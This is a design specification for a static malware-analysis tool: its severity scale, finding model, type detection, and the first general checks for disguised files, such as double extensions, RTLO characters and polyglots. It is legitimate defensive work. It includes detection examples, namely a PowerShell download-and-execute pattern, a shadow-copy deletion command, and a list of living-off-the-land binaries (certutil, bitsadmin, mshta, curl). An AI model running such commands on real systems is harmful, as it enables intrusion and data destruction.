# malscope — 02 Check Catalog (Static Analysis)

> **Version:** v1.0 · **Date:** 2026-10-29 · **Owner:** Malware Analysis (senior analyst) · **Readers:** PM, architect, developers, test
> **Knowledge base:** `docs/reference/static_analysis_checklist.md` (hereafter **CL**; section numbers refer to CL)
> **Consistent with:** `01_PRD.md` (FR-16..FR-31, NFR-03/04), `03_AI_SCORING.md` (finding model §3.2, deterministic score §7)
> **Scope:** **Static** analysis only. The sample is never executed or emulated under any circumstances and no network connection is made (PRD NFR-01/02). Every check runs in Python, without human intervention and deterministically.
> **Out of scope:** Producing malicious code, exploits or bypass techniques. This document defines **detection logic** only.

---

## Contents

1. Basic concepts and design principles
2. Severity scale
3. Check metadata and finding fields (PRD alignment)
4. Check counting rule and output metrics
5. Finding merging, suppression and the evidence model
6. Real type taxonomy, text view and child artifacts
7. Resource limits and safe parsing rules
8. Check catalog (GEN, STR, PE, NET, ELF, MAC, OFF, RTF, PDF, ONE, LNK, SCR, ARC, HTM, WIN, MSI, EML, APK, JAR, CMB)
9. Deterministic fallback risk score
10. Input to AI scoring
11. Harmless synthetic test samples
12. Summary counts, phase plan and open issues

---

## 1. Basic Concepts and Design Principles

| Concept | Definition |
|---|---|
| **Artifact** | Every byte sequence that is analysed: the root file or a **child** extracted from it (an archive entry, an OLE stream, an embedded file, a decoded blob, VBA source, an LNK command line). Every artifact has its own SHA256, a `parent_sha256` value and a location (CL 2.2, PRD FR-12). |
| **Check** | A deterministic test with an ID that answers a single **question** (PRD FR-16). Example: "Does the PE have an RWX section?". |
| **Finding** | The **single** record a check with a `hit` result produces for one artifact. It carries one or more pieces of **evidence**. |
| **Evidence** | A concrete observation supporting the finding: value, offset/location, matching pattern ID and short context (defanged). |
| **Feature extraction** | Measurements that always run and have no "no finding" result: hashes, size, real type, import list, section table. **They are not checks and are not counted.** They are inputs to checks and are written to the report as metadata. |
| **Correlation check (CMB)** | A check that uses the **findings** of other checks as input. It has its own ID and is counted separately. |

**Design principles**

1. **Static only [S].** The [E] (emulation) and [D] (dynamic) steps in CL 0.3 are out of scope. No script fragment is executed, including the "IEX → Write-Output" technique. Decoding is a pure Python data transformation: base64, hex, single-byte XOR, zlib/gzip, UTF-16LE, joining char-code arrays.
2. **Routing is by real type, not by extension** (CL G3, PRD FR-02). The extension is used only as a **hint** in deception checks (GEN-001..006) and script language guessing.
3. **Capability ≠ behaviour** (CL G5). Finding texts are written as "Y was found, indicating capability X", never "it did X".
4. **Never say "clean"** (CL G6, PRD FR-31). The absence of findings means "no evidence was found within the scope of these checks".
5. **Explainability:** Every finding is reported with: check ID, human-readable description, evidence, severity rationale, ATT&CK ID and FP note. There are no black-box points.
6. **Determinism** (PRD FR-21): The same input, the same check version and the same configuration always produce the same findings. The only time-dependent check is PE-022 ("future date"); the reference time is pinned once at the start of the run and written to the report.
7. **Recursive analysis** (CL G7): Every extracted child goes through the same pipeline. Checks are selected according to the child's **own** real type.

---

## 2. Severity Scale

The same definitions as PRD FR-26 are used. This section adds decision rules for consistent application in the catalog.

| Level | Definition | Decision rule (for check authors) | Example |
|---|---|---|---|
| **critical** | **Evidence of malicious intent or capability on its own.** CL 11.2 override class. Practically never seen in legitimate software. | Given only in these cases: (a) a verified family YARA rule, (b) a known exploit structure (Equation Editor, OLE2Link, `ms-msdt:`), (c) a download + execute chain **in a single statement**, (d) a pattern whose only purpose is attack (GrimResource, ClickFix writing a command to the clipboard), (e) CMB checks where several independent strong indicators combine on the same artifact. | The Follina scheme; `IEX(...DownloadString(...))`; a LOLBin + argument padding in an LNK |
| **high** | **Strong indicator.** Legitimate use is rare; if present it must be explainable. Not enough for a Malicious verdict on its own. | Structures regularly seen in attack chains and exceptional in legitimate distribution. | Auto-exec macro; LNK target `powershell.exe`; RTLO in the file name; the injection API triad |
| **medium** | **Raises suspicion.** Also seen in legitimate software; gains meaning from context. | The "frequent in abuse, but also present in legitimate use" class. | Packer section name; presence of a VBA macro; encrypted archive; JavaScript in a PDF |
| **low** | **Weak signal or hygiene anomaly.** Its value emerges together with other findings. | Toolchain differences, missing signatures, timestamp anomalies, ordinary strings on their own. | Unsigned PE; TLS callback; high global entropy |
| **info** | **Context information.** Its score contribution is **zero**. Provides explanation for the analyst and the AI. | The check must also be able to produce a "no finding" result. Measurements that are always positive are **features**, not checks. | URL list; installer detection; coverage gap |

**Dynamic severity (PRD FR-27):** Every check has a **base severity** (`default_severity`). If the deterministic conditions written in the catalog in the form `→ X: condition` are met, the severity is raised. These conditions look only at **the same check's evidence** or **the same artifact's features** (real type, size, signed/unsigned, claimed extension). Any condition that depends on another check's **finding** is defined as a separate CMB check. When an escalation happens, the reason is written to the finding's `description` field and the `severity_reason` field is filled in.

**Shared features:** Some escalation or exception conditions look at **features** shared by several checks: `ctx.installer` (installer/SFX/wrapper detection; GEN-015 reports this feature), `ctx.signed` (is there a security directory), `ctx.decoded_children` (real types of decoded children), `ctx.text` (text view). This is not a dependency on a finding: the feature is computed even if the check does not run (e.g. `disabled_by_config`). That way the order in which checks run does not change the result (PRD FR-21).

**Severity lowering:** Not in the MVP. Trust signals (a valid signature etc.) affect only the score, not the severity (Section 9).

---

## 3. Check Metadata and Finding Fields (PRD Alignment)

### 3.1 Check metadata (PRD FR-16 + this catalog's additions)

| Field | In the PRD | Counterpart in the catalog / note |
|---|---|---|
| `id` | Yes | The ID in this catalog (`PE-005`). **For PRD alignment see 3.3.** |
| `title` | Yes | Check title |
| `description` | Yes | Produced from the "Logic" + "Rationale" fields; contains the CL section reference |
| `applies_to` | Yes | The "Type" field (type IDs or groups from Section 6.1) |
| `default_severity` | Yes | The base value in the "Severity" field |
| `attack` | Yes | The "ATT&CK" field |
| `score_category` | Yes | `delivery` / `structure` / `capability` / `signature` / `meta` (the same enum as `03_AI_SCORING.md` §3.2 and §7.2). `threat_intel` and `context` are not produced by any check in the MVP. |
| `requires` | Yes | Optional dependencies in the "Lib" field (`stdlib` does not count as a dependency) |
| `version` | Yes | All checks start at `1.0.0` |
| `rule_ref` | (document 03) | The `weights.yaml` key. If given in the catalog, those points are used; otherwise the default points for the severity (Section 9). |
| `dedup_key` | (document 03) | Counts findings that catch the same capability from different checks only once in the score (Section 9.3) |
| `suppresses` | New | Section 5.3 |
| `priority` | New | `MVP` or `NEXT` (next phase) |
| `checklist_ref` | New | CL section number (PRD FR-24: "every check must reference a CL item") |

### 3.2 Finding fields

A finding carries all the fields in PRD FR-25. The catalog fills them as follows:

| Field | How it is filled from the catalog |
|---|---|
| `id` | `F-0001`… (in PRD FR-21 order; not the check ID) |
| `check_id`, `title`, `attack`, `references` | From the check metadata |
| `severity` | The base severity; the escalated value if an escalation condition applies |
| `confidence` | Derived from the evidence kind by default: `static-structure` and `decoded-string` → `high`, `static-string` → `medium`, `inferred` → `low`. If the catalog has a "Confidence:" line, that is used. |
| `evidence_type` | `static-structure` (a value read from a format field: LNK target, rels `Target`, CustomAction `Type`), `static-string`, `decoded-string`, `inferred` (inference from the presence of imports or structures). **`emulated` is never produced.** Note: `static-structure` is used instead of `static-code` from CL 6.10; its mapping to the scoring document is in Section 12.3. |
| `evidence` | The evidence kinds in Section 5.2. The value is at most 512 characters (PRD FR-25); the copy sent to the AI is truncated further by the redaction in document 03. |
| `description` | The check's rationale text + the dynamic severity reason |
| `recommendation` | A fixed text in the check module (e.g. "Inspect the VBA source; escalate to dynamic analysis") |
| `tags` | Score category + check family (e.g. `delivery`, `lnk`) |

### 3.3 Check ID format

PRD FR-16 gives an example in the `CATEGORY.SUB.NAME` form (`PE.SECTION.RWX`). The task definition, however, asks for the `FAMILY-NNN` form. **Proposal:** the `id` field is `FAMILY-NNN` (short, sortable, usable verbally by the PM and SOC). An optional `slug` field (`PE.SECTION.RWX`) is added as a readable alias. `--enable/--disable CHECK_GLOB` in the CLI matches both fields. Mapping of the checks named in the PRD and document 03:

| Name in the PRD / 03 | ID in this catalog |
|---|---|
| `PE.SECTION.RWX` (FR-16 example) | PE-005 |
| `ARCHIVE.ENTRY.PATH_TRAVERSAL` (NFR-03) | ARC-001 |
| `CORE.COVERAGE.NO_TYPE_PACK` (FR-23) | GEN-021 |
| Zip bomb finding (NFR-03) | ARC-005 |
| `limit_reached` finding (NFR-03) | GEN-022 (size-related padding suspicion additionally GEN-013) |
| Polyglot finding (FR-09) | GEN-007 |
| Corrupt/truncated file finding (FR-22) | GEN-012 |
| Encrypted container finding (FR-14) | ARC-004, OFF-016, PDF-012 |
| YARA rule file (FR-19) | GEN-020 |
| `STR-007` injection marker (03 §3.3) | STR-007 (same ID) |

It is proposed to the PM that the PRD be updated to this form (Section 12.3).

---

## 4. Check Counting Rule and Output Metrics

### 4.1 Statuses (identical to PRD FR-18)

Every `(check, artifact)` pair gets exactly **one** status:

| Status | When | Included in the "evaluated checks" count? |
|---|---|---|
| `passed` | The check ran and produced no finding | Yes |
| `hit` | The check ran and produced a finding (even if suppressed) | Yes |
| `not_applicable` | The artifact's real type does not match `applies_to` | No |
| `skipped` | Applicable but not run. A sub-reason is mandatory: `missing_dependency`, `disabled_by_config`, `limit_reached`, `timeout`, `parse_failed`, `encrypted` | No |
| `error` | Unexpected exception | No |

Invariant rule (PRD FR-19, AC-06): `passed + hit + not_applicable + skipped + error = registered_checks × artifacts`.

### 4.2 Counting rules

| Rule | Description |
|---|---|
| **K1. One ID is one check.** | The counted unit is the check ID. How many patterns, regexes or API names the check contains does **not change** the count (PRD FR-19 "no count inflation"). |
| **K2. Different question, different ID.** | If a pattern list represents different **capabilities or techniques**, it is split into separate IDs. Splitting test: "Do these patterns fall under a different ATT&CK technique **or** a different `score_category`/`rule_ref` value?" If yes, a separate ID is given. Different spellings of the same technique (`IEX`, `Invoke-Expression`, `` I`E`X ``, `&(gal i*x)`) stay within the same ID. |
| **K3. A YARA rule file is a single check.** | GEN-020 counts as one check regardless of how many rules it contains. The number of rules evaluated is written to the `yara_rules_evaluated` field (PRD FR-19, AC-07). |
| **K4. Feature extraction is not counted.** | Hashes, size, type detection, import/section listing and string extraction are not checks. |
| **K5. Applicability is determined by real type.** | PE checks are `not_applicable` for a PDF and do not enter the "evaluated" count. |
| **K6. Counting is per artifact.** | Every check is counted once for every artifact it applies to. With a root + 3 children, GEN-001 has been evaluated four times. The report shows both per-artifact and total counts. |
| **K7. CMB checks are counted separately.** | They are counted like normal checks, with their own `applies_to` rules. |
| **K8. The pattern count is a secondary metric.** | `patterns_evaluated` is reported only for transparency; it is not the headline metric. |
| **K9. A suppressed finding is a `hit`.** | A suppressed finding shows that the check ran, so the status is `hit`. However it does not enter `findings.total` or the score (Section 5.3). |

**Example:** PE-010 "injection API set", containing 60 suspicious APIs, is **1** check. PE-010 (injection) and PE-014 (keylogging) are separate because their ATT&CK techniques differ (T1055 / T1056.001). A YARA file with 50 rules is 1 check, and `yara_rules_evaluated = 50`.

### 4.3 Output metrics (example)

```json
"check_stats": {
  "registered_checks": 194,
  "artifacts": 4,
  "evaluated": 118,
  "passed": 109, "hit": 9,
  "not_applicable": 656,
  "skipped": {"total": 2, "missing_dependency": 2},
  "error": 0,
  "coverage_ratio": 0.983,
  "by_artifact": [
    {"path": "invoice.zip", "type": "zip", "evaluated": 39, "hit": 2},
    {"path": "invoice.zip > Invoice.lnk", "type": "lnk", "evaluated": 34, "hit": 4}
  ],
  "yara_rules_evaluated": 50,
  "patterns_evaluated": 1843
},
"finding_stats": {
  "total": 9, "suppressed": 1,
  "by_severity": {"critical": 1, "high": 3, "medium": 2, "low": 1, "info": 2},
  "risk_relevant": 7
}
```

Console headline (PRD FR-37): `118 checks evaluated on 4 artifacts (passed 109 · hit 9 · skipped 2). 9 findings: 1 critical, 3 high, 2 medium, 1 low, 2 info.`

---

## 5. Finding Merging, Suppression and the Evidence Model

### 5.1 Merging (dedup)

- **Key:** `(check_id, artifact_sha256)`. However many matches the same check has on the same artifact, a **single finding** is produced. Each match becomes a piece of **evidence**. (PRD FR-28 says "same location"; this catalog applies a stricter rule: different locations on the same artifact are also gathered into one finding and the locations are kept as evidence. That way a string occurring 40 times does not produce 40 findings.)
- **Evidence deduplication:** Evidence is deduplicated by the `(kind, normalised value)` pair. If the same URL occurs 40 times, a single piece of evidence is written; `occurrences: 40` and the first 5 offsets are kept.
- **Evidence cap:** 20 pieces of evidence per finding. The rest is cut; `evidence_total` and `evidence_truncated: true` are written. Ordering: first the evidence that raises the severity, then the order of first appearance in the file.
- **Evidence value:** At most 512 characters; long values are shortened in the middle (`…`). Network IOCs are **defanged** in the report (CL G9); the machine-readable IOC attachment is separate.
- **Same content, different location:** Children with the same SHA256 (e.g. the same DLL in two archives) are analysed once (PRD FR-13). The finding is produced once; the `artifact.paths` list contains all locations.

### 5.2 Evidence kinds (`evidence[].kind`)

| `kind` | Example |
|---|---|
| `import` / `export` | `kernel32.dll!VirtualAllocEx` |
| `section` / `segment` | `.text RWX entropy=7.91` |
| `string` | `"vssadmin delete shadows"` @ `0x1A40` (ascii or utf16le) |
| `field` | `LNK.COMMAND_LINE_ARGUMENTS`, `rels:Target`, `CustomAction.Type=3078` |
| `pattern` | `pattern_id=PS_DOWNLOAD_02` + the short matching text |
| `child` | The SHA256 and real type of the decoded or extracted child |
| `metric` | `entropy=7.94`, `ratio=1450:1` |
| `finding_ref` | The finding IDs a CMB check relies on |

### 5.3 Suppression (specificity precedence)

The same observation can trigger both a general and a specific check. Example: `ms-msdt:` in a rels file triggers both STR-009 and OFF-010. To prevent double counting:

1. A check's `suppresses: [ID…]` list suppresses the general finding that has **the same evidence value on the same artifact**.
2. Suppression is at the evidence level. If the general check has other evidence (not in the specific check), the finding stays; only the overlapping evidence is removed. If no evidence is left, the finding is marked with `suppressed_by: <ID>`.
3. A suppressed finding is visible in the report but does **not** enter the `finding_stats.total` count or the score. The check status stays `hit` (K9).
4. In the catalog, the checks each check suppresses are written in the "Suppresses:" line.

---

## 6. Real Type Taxonomy, Text View and Child Artifacts

### 6.1 Type IDs (`applies_to` values)

Type detection uses the CL 3.3.1 (magic table) and 3.3.2 (ZIP subtype distinction) tables. This is feature extraction, not a check (PRD FR-06..FR-10).

| Group | Type IDs | Detection summary |
|---|---|---|
| `pe_group` | `pe_exe`, `pe_dll`, `pe_driver`, `dotnet` | `MZ` + a valid `e_lfanew` + `PE\0\0`. `dotnet` if the CLR data directory (index 14) is populated, `pe_driver` if Subsystem = 1 (Native), `pe_dll` if the `IMAGE_FILE_DLL` flag is set. `dotnet` is also in `pe_group`, so PE checks also apply to .NET. |
| — | `elf` | `7F 45 4C 46` |
| — | `macho` | `CF FA ED FE`, `CE FA ED FE`, `FE ED FA CE/CF`; for `CA FE BA BE` the CL 3.3.1 distinction rule applies (if the BE DWORD at offset 4 is < 20 it is a fat Mach-O, otherwise a Java class) |
| `office` | `ole_office`, `ooxml` | OLE2 + a `WordDocument` / `Workbook` / `Book` / `PowerPoint Document` stream; ZIP + `[Content_Types].xml` + `word/` / `xl/` / `ppt/` |
| — | `rtf`, `pdf`, `onenote`, `lnk` | CL 3.3.1 magics (`{\rt`; `%PDF` within the first 1024 bytes; OneNote GUID; LNK header + CLSID) |
| `archive` | `zip`, `rar`, `7z`, `cab`, `tar`, `gzip` | CL 3.3.1 |
| `diskimage` | `iso`, `vhd`, `vhdx`, `img` | `CD001` @ 0x8001/0x8801/0x9001; `conectix` in the last 512 bytes; `vhdxfile`; for `img`, `55 AA` at offset 510 + a FAT/NTFS OEM ID |
| `script_group` | `ps1`, `vbs`, `vbe`, `js`, `jse`, `bat`, `hta`, `wsf`, `sct`, `sh`, `py`, `php` | Text + language heuristics (6.2) |
| `script_group` (virtual) | `cmdline`, `html_script`, `pdf_js` | Text children produced by the pipeline (6.3) |
| — | `vba_source` | VBA source extracted with olevba. **Not part of `script_group`;** OFF checks apply to VBA. |
| `markup` | `html`, `svg` | `<html`, `<!DOCTYPE html` or `<svg` within the first 4 KB, after a BOM and whitespace |
| `winshortcut` | `url`, `library_ms`, `searchconnector_ms`, `scf`, `msc` | `[InternetShortcut]`, `[Shell]` or the XML root element |
| — | `msi` | OLE2 + MSI string pool streams (listed with olefile and the name encoding decoded) |
| — | `eml` | At least 3 RFC 5322 headers in the first 4 KB (`From:`, `To:`, `Subject:`, `Date:`, `Received:`, `MIME-Version:`, `Message-ID:`) |
| — | `apk`, `jar` | ZIP + `AndroidManifest.xml` + `classes*.dex`; ZIP + `META-INF/MANIFEST.MF` + `.class` |
| — | `image`, `text`, `unknown` | Image magics; text with a printable ratio > 95%; none of these |
| `*` | All types | GEN and most STR checks |

### 6.2 Script language heuristics (PRD FR-08)

The extension hint and a content score are used together. Every indicator is +1 point (at most 6 per language). If the claimed extension is a script language and that language has at least one indicator, **+2** is added to it (short PowerShell cradles carry only 1-2 indicators; ANALYST_REVIEW ANL-03). The language with the highest score is chosen; on a tie the extension wins. If the score is < 3 the type stays `text`; the language-independent SCR subset (SCR-002, SCR-003, SCR-004, SCR-005, SCR-008) also runs on `text`, the other SCR checks are `not_applicable`; STR checks still run. Confidence: score ≥ 5 → `high`, 3-4 → `medium`. Indicators marked "definitive" determine the language with `high` confidence on their own.

| Language | Content indicators |
|---|---|
| `ps1` | `\$[A-Za-z_]\w*\s*=`, `\b(Invoke|Get|Set|New|Start|Add)-[A-Z]\w+`, `-join\b`, `\[[A-Za-z.]+\]::`, `\bparam\s*\(`, `\|\s*Out-Null` |
| `vbs` | `^\s*Dim\s`, `CreateObject\(`, `WScript\.`, `End (Sub|Function)`, `On Error Resume Next`, `^\s*Set\s+\w+\s*=` |
| `js` | `\b(var|let|const)\s`, `function\s*\w*\s*\(`, `ActiveXObject`, `WScript\.`, `=>`, `\.prototype\.` |
| `bat` | `^@?echo off`, `%~[dpnxf0-9]`, `^\s*set\s+/?\w*\s*\w+=`, `\bgoto\s+:?\w+`, `%[A-Za-z_]+%`, `^\s*::` |
| `hta` | `<hta:application` (definitive) |
| `wsf` / `sct` | `<job`, `<package` / `<scriptlet`, `<registration` (definitive) |
| `sh` | Shebang `#!/bin/(ba|z|da)?sh` or `#!/usr/bin/env (bash|sh)` (definitive), `\bfi\b`, `\besac\b`, `\$\(` |
| `py` | Shebang `python` (definitive), `^import\s`, `^from\s+[\w.]+\s+import`, `def\s+\w+\(.*\):`, `if __name__ ==` |
| `php` | `<\?php` (definitive) |

`.vbe` / `.jse` encoded scripts are detected by the `#@~^` signature (SCR-001). A `vbs` or `js` child is produced by applying the Microsoft Script Encoder decode table with the stdlib (CL 4.5, `decode-vbe.py` logic).

### 6.3 Child artifacts produced by the pipeline

| Source | Child | Child type |
|---|---|---|
| Archive / disk image entry | The extracted file (within limits) | By its real type |
| OLE2 / OOXML | VBA module source (olevba decompress) | `vba_source` |
| OLE2 / OOXML / RTF | Embedded OLE object, `Ole10Native` content | By its real type |
| PDF | `/EmbeddedFile` content; `/JS` text | Real type; `pdf_js` |
| HTML / SVG / HTA | Inline `<script>` blocks | `html_script` |
| LNK | The command line made of the target + arguments; data appended to the end of the file | `cmdline`; real type |
| MSI (next phase) | `Binary` table blobs; CustomAction `Target` text | Real type; `vbs` / `js` / `cmdline` |
| OneNote (next phase) | `FileDataStoreObject` embedded files | Real type |
| EML (next phase) | MIME attachments and the HTML body | Real type; `html` |
| Encoded blob (GEN-017, SCR-002, SCR-010, HTM-002) | The decoded byte sequence | Real type |
| PE resource / overlay (PE-024, GEN-008) | An embedded PE or archive | Real type |

The decode parameter (`base64`, `xor:0x5A`, `gzip`) is kept in the child's layer record (PRD FR-12). The `evidence_type` of a finding from a child produced by decoding is `decoded-string`.

### 6.4 Text view

STR checks run on each artifact's **text view**. The text view is produced once per type and shared (PRD FR-22):

| Type | Text view |
|---|---|
| Binary files (PE, ELF, Mach-O, OLE, unknown, image) | ASCII (`[\x20-\x7E]{6,}`) and UTF-16LE (`(?:[\x20-\x7E]\x00){6,}`) strings, each with its offset |
| `ooxml`, `apk`, `jar`, ODF | The unpacked content of all XML/rels/manifest parts (part path as the location); string extraction for binary parts |
| `pdf` | The raw file + unpacked FlateDecode/ASCIIHex/ASCII85/LZW streams |
| `rtf` | Raw text + decoded strings of the `\objdata` hex |
| Scripts, HTML, SVG, EML, `.url` etc. | The full text decoded according to the BOM (UTF-8 / UTF-16LE / UTF-16BE; otherwise cp1252) |

Regexes are applied to at most the first 32 MB of the text view (ReDoS and time protection, PRD NFR-03).

---

## 7. Resource Limits and Safe Parsing Rules

The single source of limits is PRD NFR-03; only their relationship to the checks is given here.

| Limit (PRD NFR-03) | Default | Related check |
|---|---|---|
| Root file size | 512 MB | If exceeded, the first 512 MB are analysed. GEN-022 (`limit_reached`, info) and GEN-013 (padding suspicion) run. |
| Recursive depth | 8 | Deeper children are not extracted; GEN-022 |
| Children per artifact | 1,000 | GEN-022 |
| Total unpacked bytes | 2 GB | GEN-022 |
| Entry compression ratio | 100:1 and > 10 MB | ARC-005 (zip bomb, high); the entry is not unpacked |
| Time per check | 10 s | `skipped:timeout` |

**Rules for check authors**

- Regexes are written only with `re`, with **bounded** quantifiers (`{n,m}`); no nested ambiguous quantifiers. Every regex is kept in the registry with a `pattern_id` and has a unit test.
- XML is parsed only with `defusedxml` (XXE, entity expansion).
- An archive entry name is never used as a file system path (PRD FR-15).
- No check performs DNS resolution, HTTP requests or TI lookups (CL OP-1..OP-4).
- Checks use the shared parse result (`ctx.pe`, `ctx.ole`, `ctx.pdf`, `ctx.text`). If parsing fails, dependent checks become `skipped:parse_failed` and GEN-012 produces a finding (PRD FR-22).

---
## 8. Check Catalog

### 8.0 Reading guide

Every check has the same structure:

- **Heading:** `ID — short title`
- **Meta line:** `Type` (applies_to) · `Sev.` (base severity; escalation with `→` if any) · `Cat.` (score_category and `rule_ref` if any) · `ATT&CK` · `Lib` · `Priority` · `CL` (reference section)
- **Logic:** Detection logic the developer can code directly (field, threshold, regex, byte pattern).
- **Rationale:** The reason for the severity.
- **FP:** False positive risk (low / medium / high) and its source.
- **Suppresses:** (if any) The general checks it suppresses per Section 5.3.

**Library abbreviations:** `stdlib` (re, struct, zipfile, tarfile, gzip, zlib, base64, binascii, email, hashlib, math, unicodedata), `defusedxml`, `pefile`, `dnfile`, `pyelftools`, `lief`, `oletools` (olefile, olevba, oleobj, rtfobj, msodde), `msoffcrypto`, `LnkParse3`, `pycdlib`, `py7zr`, `rarfile`, `yara-python`, `androguard`. Everything other than `stdlib` and `defusedxml` is optional; if missing, the check becomes `skipped:missing_dependency` (PRD NFR-17).

**Regex notation:** Unless stated otherwise, regexes run with `re.IGNORECASE` on the artifact's text view (6.4). Pattern lists are kept in the registry with a `pattern_id` (e.g. `PS_DL_01`). **Threshold** values are configurable (PRD FR-45); defaults are given here.

**Shared definitions** (used in several checks):

- `EXEC_TYPES` = `pe_group` ∪ {`elf`, `macho`, `msi`, `lnk`, `jar`, `apk`} ∪ `script_group` (excluding virtual types) ∪ {`hta`, `url`, `scf`, `library_ms`, `searchconnector_ms`, `msc`, `onenote`}
- `EXEC_EXT` = `.exe .dll .scr .pif .com .cpl .msi .msp .lnk .hta .js .jse .vbs .vbe .wsf .wsh .wsc .sct .ps1 .psm1 .bat .cmd .jar .reg .url .library-ms .searchconnector-ms .scf .msc .chm .iso .img .vhd .vhdx .one .xll .application .appref-ms .appx .msix .appinstaller .settingcontent-ms .inf .gadget`
- `DOC_EXT` = `.pdf .doc .docx .docm .xls .xlsx .xlsm .ppt .pptx .rtf .txt .jpg .jpeg .png .gif .csv .zip .rar .7z .html .htm`
- `LOLBINS` = `cmd, powershell, pwsh, mshta, rundll32, regsvr32, wscript, cscript, msiexec, certutil, bitsadmin, conhost, forfiles, pcalua, cmstp, installutil, msbuild, odbcconf, regasm, regsvcs, hh, wmic, schtasks, curl, msxsl, ieexec, mavinject, finger, explorer, bash, wsl, scriptrunner, syncappvpublishingserver`

---

### 8.1 GEN — General checks (all files)

#### GEN-001 — Extension / real type mismatch
`Type:` * · `Sev.:` medium → high: real type in `EXEC_TYPES` and claimed extension in `DOC_EXT` · `Cat.:` delivery (`11.3/delivery/ext_mismatch`) · `ATT&CK:` T1036.008 · `Lib:` stdlib · `Priority:` MVP · `CL:` 3.3
- **Logic:** The last extension (`os.path.splitext`, lowercased) is compared with an `extension → permitted real types` table. Examples: `.pdf→{pdf}`, `.doc→{ole_office, rtf, ooxml, html}`, `.docx→{ooxml}`, `.jpg→{image}`, `.zip→{zip}`, `.txt→{text, script_group}`. Hit if the real type is not in the permitted set. Files without an extension and extensions not in the table are `passed`. Evidence: `claimed=.pdf, real=pe_exe`.
- **Rationale:** A difference between the claimed type and the content points to an intent to deceive the user (CL G3). An executable that looks like a document is a strong indicator (PRD AC-02).
- **FP:** Medium. RTF or HTML with a `.doc` extension (old Office exports) and misnamed images. These stay at medium.

#### GEN-002 — Double extension
`Type:` * · `Sev.:` medium → high: last extension in `EXEC_EXT` · `Cat.:` delivery (`11.3/delivery/double_ext_rtlo_icon`) · `ATT&CK:` T1036.007 · `Lib:` stdlib · `Priority:` MVP · `CL:` 3.2
- **Logic:** File name regex: `\.(pdf|docx?|xlsx?|pptx?|rtf|txt|jpe?g|png|gif|csv|zip|rar|html?)[\s._-]*\.(\w{2,5})$`. Hit if the second-to-last extension is in `DOC_EXT` and the last extension differs from it. For archive/ISO entries the entry name is used.
- **Rationale:** Names like `invoice.pdf.exe` target Windows' "hide known extensions" default.
- **FP:** Low. Names like `report.pdf.zip` or `backup.tar.gz` stay at medium if the last extension is not executable; `tar.gz` is allowlisted.

#### GEN-003 — Bidi/RTLO or invisible character in the file name
`Type:` * · `Sev.:` high · `Cat.:` delivery (`11.3/delivery/double_ext_rtlo_icon`) · `ATT&CK:` T1036.002 · `Lib:` stdlib · `Priority:` MVP · `CL:` 3.2
- **Logic:** Hit if the file name contains U+202A–U+202E, U+2066–U+2069, U+200B–U+200F, U+FEFF or U+00AD. In the evidence the character is made visible as `\u{202E}` and the "displayed" form of the name (with bidi applied) is written as well.
- **Rationale:** Legitimate file names almost never need these characters. RTLO makes `fdp.exe` look like `exe.pdf`.
- **FP:** Low. U+200F (RLM) can be seen in Arabic/Hebrew file names; in that case, if only U+200F is present, the severity drops to medium. (This is not a lowering but the choice of base severity based on the evidence.)

#### GEN-004 — Whitespace padding in the file name
`Type:` * · `Sev.:` medium → high: `EXEC_EXT` follows the padding · `Cat.:` delivery (`11.3/delivery/double_ext_rtlo_icon`) · `ATT&CK:` T1036 · `Lib:` stdlib · `Priority:` MVP · `CL:` 3.2
- **Logic:** 5 or more consecutive spaces, `_`, `.` or U+3000/U+2000-200A characters in the name followed by an extension: `[\s\u2000-\u200A\u3000_.]{5,}\.\w{2,5}$`.
- **Rationale:** Hides the real extension in interfaces that truncate long names (e-mail clients, Explorer).
- **FP:** Low.

#### GEN-005 — Homoglyph or mixed script in the extension
`Type:` * · `Sev.:` medium · `Cat.:` delivery · `ATT&CK:` T1036 · `Lib:` stdlib (unicodedata) · `Priority:` MVP · `CL:` 4.12, 9.1
- **Logic:** `unicodedata.name()` is taken for every character of the last extension. Hit if there is a non-Latin character that looks Latin (Cyrillic `а е о р с х`, Greek `ο ε`, full-width `ｅｘｅ`) or if the name mixes Latin + Cyrillic/Greek letters in the same word. If the NFKC-normalised extension matches `EXEC_EXT`, this is added to the evidence.
- **Rationale:** The CVE-2025-0411 campaign used nested archives with homoglyph extensions (CL 9.1).
- **FP:** Low. Legitimate Cyrillic names do not trigger as long as the extension part is Latin.

#### GEN-006 — High-risk executable extension
`Type:` * · `Sev.:` low · `Cat.:` delivery · `ATT&CK:` T1204.002 · `Lib:` stdlib · `Priority:` MVP · `CL:` 3.2
- **Logic:** Hit if the last extension is in this set: `.scr .pif .com .cpl .hta .jse .vbe .wsf .wsh .sct .lnk .url .scf .library-ms .searchconnector-ms .msc .chm .one .xll .appinstaller .settingcontent-ms .application .gadget .reg .inf`. (`.exe`, `.dll`, `.ps1`, `.js` are not in the set because they are often legitimate.)
- **Rationale:** These extensions are rarely legitimate in an e-mail/download context. A weak signal on its own.
- **FP:** Medium (internal `.url`/`.lnk` distributions).

#### GEN-007 — Polyglot or format embedded at offset > 0
`Type:` * · `Sev.:` medium → high: embedded format is `pe`, `elf`, `macho`, `ole`, an `EXEC_TYPES` entry inside a `zip`, or `hta` · `Cat.:` structure · `ATT&CK:` T1027.009 · `Lib:` stdlib · `Priority:` MVP · `CL:` 3.3 · `PRD:` FR-09
- **Logic:** The whole file (within the limit) is scanned for these signatures: `MZ` (validated with a valid `e_lfanew` + `PE\0\0`), `\x7fELF` (valid e_ident), `PK\x03\x04` (a valid LFH: version ≤ 63, name length ≤ 1024), `%PDF-1.`, the 8-byte OLE2 header, `Rar!\x1a\x07`, `7z\xbc\xaf\x27\x1c`, `MSCF`, `{\rtf`, `<hta:application`. The primary type at offset 0 and signatures that are a normal part of the container are excluded: uncompressed entries inside ZIP/OOXML/APK/JAR, PDF streams, OLE streams, PE resources. These are already made into children by extractors. Every remaining match is a piece of evidence (offset + type). `TypeInfo.secondary_types` is also filled in.
- **Rationale:** Polyglot files evade gateway parsers (CL 3.3).
- **FP:** Medium. Installation packages (SFX), documents with embedded fonts or images. If there is a known installer signature (GEN-015), the severity is not escalated.

#### GEN-008 — Data after the end of the format (trailing data)
`Type:` image, pdf, zip, rar, 7z, gzip, lnk, rtf · `Sev.:` low → medium: trailing data ≥ 1 KB and entropy ≥ 7.0, or a recognised magic at the start of the trailing data · `Cat.:` structure · `ATT&CK:` T1027.009 · `Lib:` stdlib · `Priority:` MVP · `CL:` 3.3, 4.25
